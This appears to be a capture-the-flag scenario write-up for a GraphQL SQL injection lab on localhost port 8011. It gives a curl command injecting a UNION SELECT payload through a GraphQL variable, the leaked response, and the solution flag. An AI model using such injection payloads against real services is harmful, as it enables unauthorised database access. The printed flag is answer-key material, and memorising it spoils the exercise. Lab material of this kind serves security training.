# Scenario 011 — SQL injection via GraphQL variable

**Port:** 8011 · **Difficulty:** medium · **Mode:** black-box · **Vuln:** SQLI-GQL

Inject via the GraphQL variable:
```bash
curl -H content-type:application/json \
  -d '{"query":"{userById(id:$id){id name}}","variables":{"id":"1 UNION SELECT 1,1"}}' \
  http://localhost:8011/graphql
```
Response: `{"data":{"userById":[{"id":0,"name":"FLAG{...}"}]}}`.

## Flag
`FLAG{9ea400e409061460f951e7b2f181072b}`
